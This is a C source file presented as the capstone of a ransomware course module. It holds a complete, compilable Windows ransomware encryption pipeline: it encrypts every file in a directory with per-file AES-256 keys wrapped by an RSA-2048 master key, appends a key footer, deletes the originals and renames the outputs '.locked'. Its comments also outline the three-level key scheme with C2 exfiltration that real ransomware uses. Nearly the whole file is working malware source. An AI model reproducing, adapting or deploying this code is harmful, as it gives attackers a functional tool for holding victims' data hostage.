/*
 * crypto_pipeline.c — module 02 capstone
 *
 * Full ransomware crypto pipeline in one file. Takes everything from
 * articles 01 through 10 and wires them into a working encrypt/decrypt
 * cycle: keygen, per-file AES encryption, RSA key wrapping, file footer,
 * secure memory cleanup, and the decryptor that reverses it all.
 *
 * This is a 2-LEVEL key hierarchy:
 *
 *     master RSA keypair
 *       |
 *       +-- per-file AES-256 key (random, wrapped by master pub)
 *
 * Real ransomware usually does 3 levels: a master keypair baked into
 * the builder, a victim keypair generated on infection, and per-file
 * symmetric keys under the victim key. The victim private key then gets
 * wrapped by the master public and exfiltrated or dropped in the ransom
 * note. That way each victim has their own decryption key and paying
 * one doesn't unlock everyone else.
 *
 * We skip the victim layer here because this capstone is about the
 * crypto pipeline — the actual encrypt/wrap/footer/wipe cycle. Adding
 * the victim keypair is just doing the same RSA dance one more time
 * with a C2 component on top. The 3-level scheme belongs in the C2 and
 * infrastructure module, not the crypto one.
 *
 * Usage:
 *   crypto_pipeline.exe keygen
 *   crypto_pipeline.exe encrypt <directory>
 *   crypto_pipeline.exe decrypt <directory> <private_key.bin>
 *
 * cl.exe /O2 /W4 crypto_pipeline.c /Fe:crypto_pipeline.exe /link bcrypt.lib
 */

#include <windows.h>
#include <bcrypt.h>
#include <stdio.h>
#include <string.h>

#pragma comment(lib, "bcrypt.lib")

#define NT_SUCCESS(s) (((NTSTATUS)(s)) >= 0)

#define AES_KEY_SIZE   32
#define AES_IV_SIZE    16
#define AES_BLOCK_SIZE 16
#define RSA_KEY_BITS   2048
#define RSA_BLOB_SIZE  256   /* RSA-2048 output is always 256 bytes */
#define MAGIC          0x4D325243
#define EXTENSION      L".locked"
#define PUB_FILE       "master_pub.bin"
#define PRIV_FILE      "master_priv.bin"

/*
 * This sits at the tail of every encrypted file.
 * The decryptor reads it backwards from EOF to find the wrapped
 * AES key, the IV, and the original size (to strip PKCS#7 padding).
 * The magic lets us tell our files from garbage.
 *
 *   offset  field                  size
 *   0x000   RSA-wrapped AES key    256
 *   0x100   IV                      16
 *   0x110   original file size       8
 *   0x118   magic 0x4D325243        4
 *                            total: 284
 */
#pragma pack(push, 1)
typedef struct {
    BYTE    encrypted_key[RSA_BLOB_SIZE];
    BYTE    iv[AES_IV_SIZE];
    DWORD64 original_size;
    DWORD   magic;
} FileFooter;
#pragma pack(pop)


static void die(const char *msg, NTSTATUS status) {
    fprintf(stderr, "[!] %s (0x%08X)\n", msg, (unsigned)status);
    exit(1);
}

static void secure_wipe(void *p, size_t n) {
    SecureZeroMemory(p, n);
}

static void gen_random(BYTE *buf, ULONG len) {
    NTSTATUS s = BCryptGenRandom(NULL, buf, len, BCRYPT_USE_SYSTEM_PREFERRED_RNG);
    if (!NT_SUCCESS(s)) die("BCryptGenRandom failed", s);
}


/* ---------- RSA ---------- */

static BCRYPT_KEY_HANDLE rsa_generate(void) {
    BCRYPT_ALG_HANDLE alg;
    BCRYPT_KEY_HANDLE key;
    NTSTATUS s;

    s = BCryptOpenAlgorithmProvider(&alg, BCRYPT_RSA_ALGORITHM, NULL, 0);
    if (!NT_SUCCESS(s)) die("open RSA provider", s);

    s = BCryptGenerateKeyPair(alg, &key, RSA_KEY_BITS, 0);
    if (!NT_SUCCESS(s)) die("generate RSA pair", s);

    s = BCryptFinalizeKeyPair(key, 0);
    if (!NT_SUCCESS(s)) die("finalize RSA pair", s);

    BCryptCloseAlgorithmProvider(alg, 0);
    return key;
}

static void rsa_export(BCRYPT_KEY_HANDLE key, const char *pub_path, const char *priv_path) {
    ULONG pub_size, priv_size;
    BYTE *pub_blob, *priv_blob;
    NTSTATUS s;
    FILE *f;

    /* query sizes first, then export */
    s = BCryptExportKey(key, NULL, BCRYPT_RSAPUBLIC_BLOB, NULL, 0, &pub_size, 0);
    if (!NT_SUCCESS(s)) die("query pub size", s);
    pub_blob = (BYTE *)malloc(pub_size);
    s = BCryptExportKey(key, NULL, BCRYPT_RSAPUBLIC_BLOB, pub_blob, pub_size, &pub_size, 0);
    if (!NT_SUCCESS(s)) die("export pub", s);

    s = BCryptExportKey(key, NULL, BCRYPT_RSAFULLPRIVATE_BLOB, NULL, 0, &priv_size, 0);
    if (!NT_SUCCESS(s)) die("query priv size", s);
    priv_blob = (BYTE *)malloc(priv_size);
    s = BCryptExportKey(key, NULL, BCRYPT_RSAFULLPRIVATE_BLOB, priv_blob, priv_size, &priv_size, 0);
    if (!NT_SUCCESS(s)) die("export priv", s);

    /* blob format on disk: 4 bytes length prefix then the raw CNG blob */
    f = fopen(pub_path, "wb");
    if (!f) die("write pub file", 0);
    fwrite(&pub_size, sizeof(ULONG), 1, f);
    fwrite(pub_blob, 1, pub_size, f);
    fclose(f);

    f = fopen(priv_path, "wb");
    if (!f) die("write priv file", 0);
    fwrite(&priv_size, sizeof(ULONG), 1, f);
    fwrite(priv_blob, 1, priv_size, f);
    fclose(f);

    printf("[+] Public key  -> %s (%lu bytes)\n", pub_path, pub_size);
    printf("[+] Private key -> %s (%lu bytes)\n", priv_path, priv_size);

    secure_wipe(priv_blob, priv_size);
    free(pub_blob);
    free(priv_blob);
}

static BCRYPT_KEY_HANDLE rsa_import(const char *path, const wchar_t *blob_type) {
    BCRYPT_ALG_HANDLE alg;
    BCRYPT_KEY_HANDLE key;
    NTSTATUS s;
    FILE *f;
    ULONG blob_size;
    BYTE *blob;

    f = fopen(path, "rb");
    if (!f) die("open key file", 0);
    fread(&blob_size, sizeof(ULONG), 1, f);
    blob = (BYTE *)malloc(blob_size);
    fread(blob, 1, blob_size, f);
    fclose(f);

    s = BCryptOpenAlgorithmProvider(&alg, BCRYPT_RSA_ALGORITHM, NULL, 0);
    if (!NT_SUCCESS(s)) die("open RSA provider", s);

    s = BCryptImportKeyPair(alg, NULL, blob_type, &key, blob, blob_size, 0);
    if (!NT_SUCCESS(s)) die("import RSA key", s);

    BCryptCloseAlgorithmProvider(alg, 0);
    free(blob);
    return key;
}

/* OAEP-SHA256 — always. textbook RSA is broken, see article 03 */
static ULONG rsa_wrap(BCRYPT_KEY_HANDLE key, BYTE *plain, ULONG plain_len,
                      BYTE *out, ULONG out_len) {
    BCRYPT_OAEP_PADDING_INFO pad = { BCRYPT_SHA256_ALGORITHM, NULL, 0 };
    ULONG result;
    NTSTATUS s = BCryptEncrypt(key, plain, plain_len, &pad, NULL, 0,
                               out, out_len, &result, BCRYPT_PAD_OAEP);
    if (!NT_SUCCESS(s)) die("RSA wrap", s);
    return result;
}

static ULONG rsa_unwrap(BCRYPT_KEY_HANDLE key, BYTE *cipher, ULONG cipher_len,
                        BYTE *out, ULONG out_len) {
    BCRYPT_OAEP_PADDING_INFO pad = { BCRYPT_SHA256_ALGORITHM, NULL, 0 };
    ULONG result;
    NTSTATUS s = BCryptDecrypt(key, cipher, cipher_len, &pad, NULL, 0,
                               out, out_len, &result, BCRYPT_PAD_OAEP);
    if (!NT_SUCCESS(s)) die("RSA unwrap", s);
    return result;
}


/* ---------- AES-256-CBC ---------- */

typedef struct {
    BCRYPT_ALG_HANDLE alg;
    BCRYPT_KEY_HANDLE key;
    BYTE *key_obj;
    ULONG key_obj_size;
} AesCtx;

static AesCtx aes_init(BYTE raw_key[AES_KEY_SIZE]) {
    AesCtx ctx;
    ULONG tmp;
    NTSTATUS s;

    s = BCryptOpenAlgorithmProvider(&ctx.alg, BCRYPT_AES_ALGORITHM, NULL, 0);
    if (!NT_SUCCESS(s)) die("open AES provider", s);

    s = BCryptSetProperty(ctx.alg, BCRYPT_CHAINING_MODE,
                          (BYTE *)BCRYPT_CHAIN_MODE_CBC, sizeof(BCRYPT_CHAIN_MODE_CBC), 0);
    if (!NT_SUCCESS(s)) die("set CBC mode", s);

    s = BCryptGetProperty(ctx.alg, BCRYPT_OBJECT_LENGTH,
                          (BYTE *)&ctx.key_obj_size, sizeof(ULONG), &tmp, 0);
    if (!NT_SUCCESS(s)) die("get key obj size", s);

    ctx.key_obj = (BYTE *)malloc(ctx.key_obj_size);

    s = BCryptGenerateSymmetricKey(ctx.alg, &ctx.key, ctx.key_obj,
                                   ctx.key_obj_size, raw_key, AES_KEY_SIZE, 0);
    if (!NT_SUCCESS(s)) die("generate AES key", s);

    return ctx;
}

static void aes_free(AesCtx *ctx, BYTE raw_key[AES_KEY_SIZE]) {
    BCryptDestroyKey(ctx->key);
    BCryptCloseAlgorithmProvider(ctx->alg, 0);
    secure_wipe(ctx->key_obj, ctx->key_obj_size);
    secure_wipe(raw_key, AES_KEY_SIZE);
    free(ctx->key_obj);
}


/* ---------- per-file encrypt ---------- */

static int encrypt_file(const wchar_t *path, BCRYPT_KEY_HANDLE rsa_pub) {
    FILE *f = _wfopen(path, L"rb");
    if (!f) return 0;

    fseek(f, 0, SEEK_END);
    DWORD64 file_size = (DWORD64)_ftelli64(f);
    fseek(f, 0, SEEK_SET);

    if (file_size == 0) { fclose(f); return 0; }

    /* fresh key + iv for every single file */
    BYTE aes_key[AES_KEY_SIZE];
    BYTE iv[AES_IV_SIZE];
    BYTE iv_copy[AES_IV_SIZE];
    gen_random(aes_key, AES_KEY_SIZE);
    gen_random(iv, AES_IV_SIZE);
    memcpy(iv_copy, iv, AES_IV_SIZE);  /* BCryptEncrypt eats the IV in-place */

    BYTE *plaintext = (BYTE *)malloc((size_t)file_size);
    if (!plaintext) { fclose(f); return 0; }
    fread(plaintext, 1, (size_t)file_size, f);
    fclose(f);

    AesCtx ctx = aes_init(aes_key);

    ULONG padded_size = (ULONG)(((file_size + AES_BLOCK_SIZE) / AES_BLOCK_SIZE) * AES_BLOCK_SIZE);
    BYTE *ciphertext = (BYTE *)malloc(padded_size);
    ULONG cipher_len;

    NTSTATUS s = BCryptEncrypt(ctx.key, plaintext, (ULONG)file_size, NULL,
                               iv_copy, AES_IV_SIZE,
                               ciphertext, padded_size, &cipher_len,
                               BCRYPT_BLOCK_PADDING);
    secure_wipe(plaintext, (size_t)file_size);
    free(plaintext);

    if (!NT_SUCCESS(s)) {
        aes_free(&ctx, aes_key);
        free(ciphertext);
        return 0;
    }

    /* build footer: wrap the AES key with RSA, store IV and original size */
    FileFooter footer;
    memset(&footer, 0, sizeof(footer));
    rsa_wrap(rsa_pub, aes_key, AES_KEY_SIZE, footer.encrypted_key, RSA_BLOB_SIZE);
    memcpy(footer.iv, iv, AES_IV_SIZE);
    footer.original_size = file_size;
    footer.magic = MAGIC;

    /* done with key material — wipe it now, not later */
    aes_free(&ctx, aes_key);
    secure_wipe(iv, AES_IV_SIZE);

    wchar_t out_path[MAX_PATH];
    swprintf(out_path, MAX_PATH, L"%s%s", path, EXTENSION);

    f = _wfopen(out_path, L"wb");
    if (!f) { free(ciphertext); return 0; }
    fwrite(ciphertext, 1, cipher_len, f);
    fwrite(&footer, 1, sizeof(FileFooter), f);
    fclose(f);

    free(ciphertext);
    _wremove(path);

    return 1;
}


/* ---------- per-file decrypt ---------- */

static int decrypt_file(const wchar_t *path, BCRYPT_KEY_HANDLE rsa_priv) {
    FILE *f = _wfopen(path, L"rb");
    if (!f) return 0;

    fseek(f, 0, SEEK_END);
    long long total = _ftelli64(f);
    if (total <= (long long)sizeof(FileFooter)) { fclose(f); return 0; }

    /* read footer from the tail */
    fseek(f, (long)(total - sizeof(FileFooter)), SEEK_SET);
    FileFooter footer;
    fread(&footer, 1, sizeof(FileFooter), f);

    if (footer.magic != MAGIC) {
        fclose(f);
        fprintf(stderr, "    [!] bad magic — not ours\n");
        return 0;
    }

    ULONG cipher_len = (ULONG)(total - sizeof(FileFooter));
    fseek(f, 0, SEEK_SET);
    BYTE *ciphertext = (BYTE *)malloc(cipher_len);
    fread(ciphertext, 1, cipher_len, f);
    fclose(f);

    /* unwrap per-file AES key with the master private key */
    BYTE aes_key[AES_KEY_SIZE];
    ULONG key_len = rsa_unwrap(rsa_priv, footer.encrypted_key, RSA_BLOB_SIZE,
                                aes_key, AES_KEY_SIZE);
    if (key_len != AES_KEY_SIZE) {
        free(ciphertext);
        return 0;
    }

    BYTE iv[AES_IV_SIZE];
    memcpy(iv, footer.iv, AES_IV_SIZE);

    AesCtx ctx = aes_init(aes_key);

    BYTE *plaintext = (BYTE *)malloc(cipher_len);
    ULONG plain_len;

    NTSTATUS s = BCryptDecrypt(ctx.key, ciphertext, cipher_len, NULL,
                               iv, AES_IV_SIZE,
                               plaintext, cipher_len, &plain_len,
                               BCRYPT_BLOCK_PADDING);
    free(ciphertext);
    aes_free(&ctx, aes_key);

    if (!NT_SUCCESS(s)) {
        free(plaintext);
        return 0;
    }

    /* strip .locked to get back the original name */
    wchar_t out_path[MAX_PATH];
    wcsncpy(out_path, path, MAX_PATH);
    size_t len = wcslen(out_path);
    size_t ext_len = wcslen(EXTENSION);
    if (len > ext_len && wcscmp(out_path + len - ext_len, EXTENSION) == 0)
        out_path[len - ext_len] = L'\0';
    else
        swprintf(out_path, MAX_PATH, L"%s.decrypted", path);

    /* write original_size, not plain_len — strips PKCS#7 padding */
    f = _wfopen(out_path, L"wb");
    if (!f) { free(plaintext); return 0; }
    fwrite(plaintext, 1, (size_t)footer.original_size, f);
    fclose(f);

    secure_wipe(plaintext, plain_len);
    free(plaintext);
    _wremove(path);

    return 1;
}


/* ---------- directory walk ---------- */

static void process_directory(const wchar_t *dir, BCRYPT_KEY_HANDLE rsa_key, int encrypting) {
    wchar_t pattern[MAX_PATH];
    swprintf(pattern, MAX_PATH, L"%s\\*", dir);

    WIN32_FIND_DATAW fd;
    HANDLE h = FindFirstFileW(pattern, &fd);
    if (h == INVALID_HANDLE_VALUE) return;

    int count = 0;
    do {
        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;

        wchar_t full[MAX_PATH];
        swprintf(full, MAX_PATH, L"%s\\%s", dir, fd.cFileName);

        if (encrypting) {
            if (wcsstr(fd.cFileName, EXTENSION)) continue;
            if (wcsstr(fd.cFileName, L"master_")) continue;
            wprintf(L"    [*] Encrypting: %s\n", fd.cFileName);
            if (encrypt_file(full, rsa_key)) count++;
        } else {
            if (!wcsstr(fd.cFileName, EXTENSION)) continue;
            wprintf(L"    [*] Decrypting: %s\n", fd.cFileName);
            if (decrypt_file(full, rsa_key)) count++;
        }
    } while (FindNextFileW(h, &fd));

    FindClose(h);
    printf("[+] %s %d files\n", encrypting ? "Encrypted" : "Decrypted", count);
}


int wmain(int argc, wchar_t *argv[]) {
    printf("\n");
    printf("  Ransomware Crypto Pipeline\n");
    printf("  Module 02 Capstone — 2-level key hierarchy\n");
    printf("  AES-256-CBC + RSA-2048-OAEP + per-file keys\n\n");

    if (argc < 2) {
        printf("Usage:\n");
        printf("  crypto_pipeline.exe keygen\n");
        printf("  crypto_pipeline.exe encrypt <directory>\n");
        printf("  crypto_pipeline.exe decrypt <directory> <private_key.bin>\n\n");
        printf("Key hierarchy (2-level, this capstone):\n");
        printf("  master RSA-2048 keypair\n");
        printf("    +-- per-file AES-256 key (CSPRNG, RSA-wrapped in footer)\n\n");
        printf("Production ransomware adds a 3rd level:\n");
        printf("  master RSA keypair (attacker, never leaves C2)\n");
        printf("    +-- victim RSA keypair (generated on infection)\n");
        printf("          +-- per-file AES key\n");
        printf("  ...so paying one victim doesn't unlock the rest.\n");
        printf("  That layer is a C2 concern, not a crypto one.\n\n");
        printf("Footer layout (%zu bytes):\n", sizeof(FileFooter));
        printf("  [0x000] RSA-wrapped AES key   256 bytes\n");
        printf("  [0x100] IV                      16 bytes\n");
        printf("  [0x110] original file size        8 bytes\n");
        printf("  [0x118] magic                 0x%08X\n", MAGIC);
        return 0;
    }

    if (wcscmp(argv[1], L"keygen") == 0) {
        printf("[*] Generating RSA-2048 keypair...\n");
        BCRYPT_KEY_HANDLE key = rsa_generate();
        rsa_export(key, PUB_FILE, PRIV_FILE);
        BCryptDestroyKey(key);
        printf("[+] Done. Keep master_priv.bin SECRET.\n");
    }
    else if (wcscmp(argv[1], L"encrypt") == 0 && argc >= 3) {
        printf("[*] Loading master public key...\n");
        BCRYPT_KEY_HANDLE pub = rsa_import(PUB_FILE, BCRYPT_RSAPUBLIC_BLOB);

        printf("[*] Encrypting directory: %ls\n", argv[2]);
        printf("[*] Scheme: per-file AES-256-CBC, RSA-2048-OAEP wrapped\n");
        printf("[*] RNG: BCryptGenRandom (CSPRNG)\n\n");

        process_directory(argv[2], pub, 1);
        BCryptDestroyKey(pub);

        printf("\n[+] Encryption complete.\n");
        printf("[!] Without master_priv.bin, these files are gone.\n");
    }
    else if (wcscmp(argv[1], L"decrypt") == 0 && argc >= 4) {
        char priv_path[MAX_PATH];
        wcstombs(priv_path, argv[3], MAX_PATH);

        printf("[*] Loading private key: %s\n", priv_path);
        BCRYPT_KEY_HANDLE priv = rsa_import(priv_path, BCRYPT_RSAFULLPRIVATE_BLOB);

        printf("[*] Decrypting directory: %ls\n\n", argv[2]);

        process_directory(argv[2], priv, 0);
        BCryptDestroyKey(priv);

        printf("\n[+] Decryption complete.\n");
    }
    else {
        printf("[!] Invalid arguments. Run without args for usage.\n");
    }

    return 0;
}
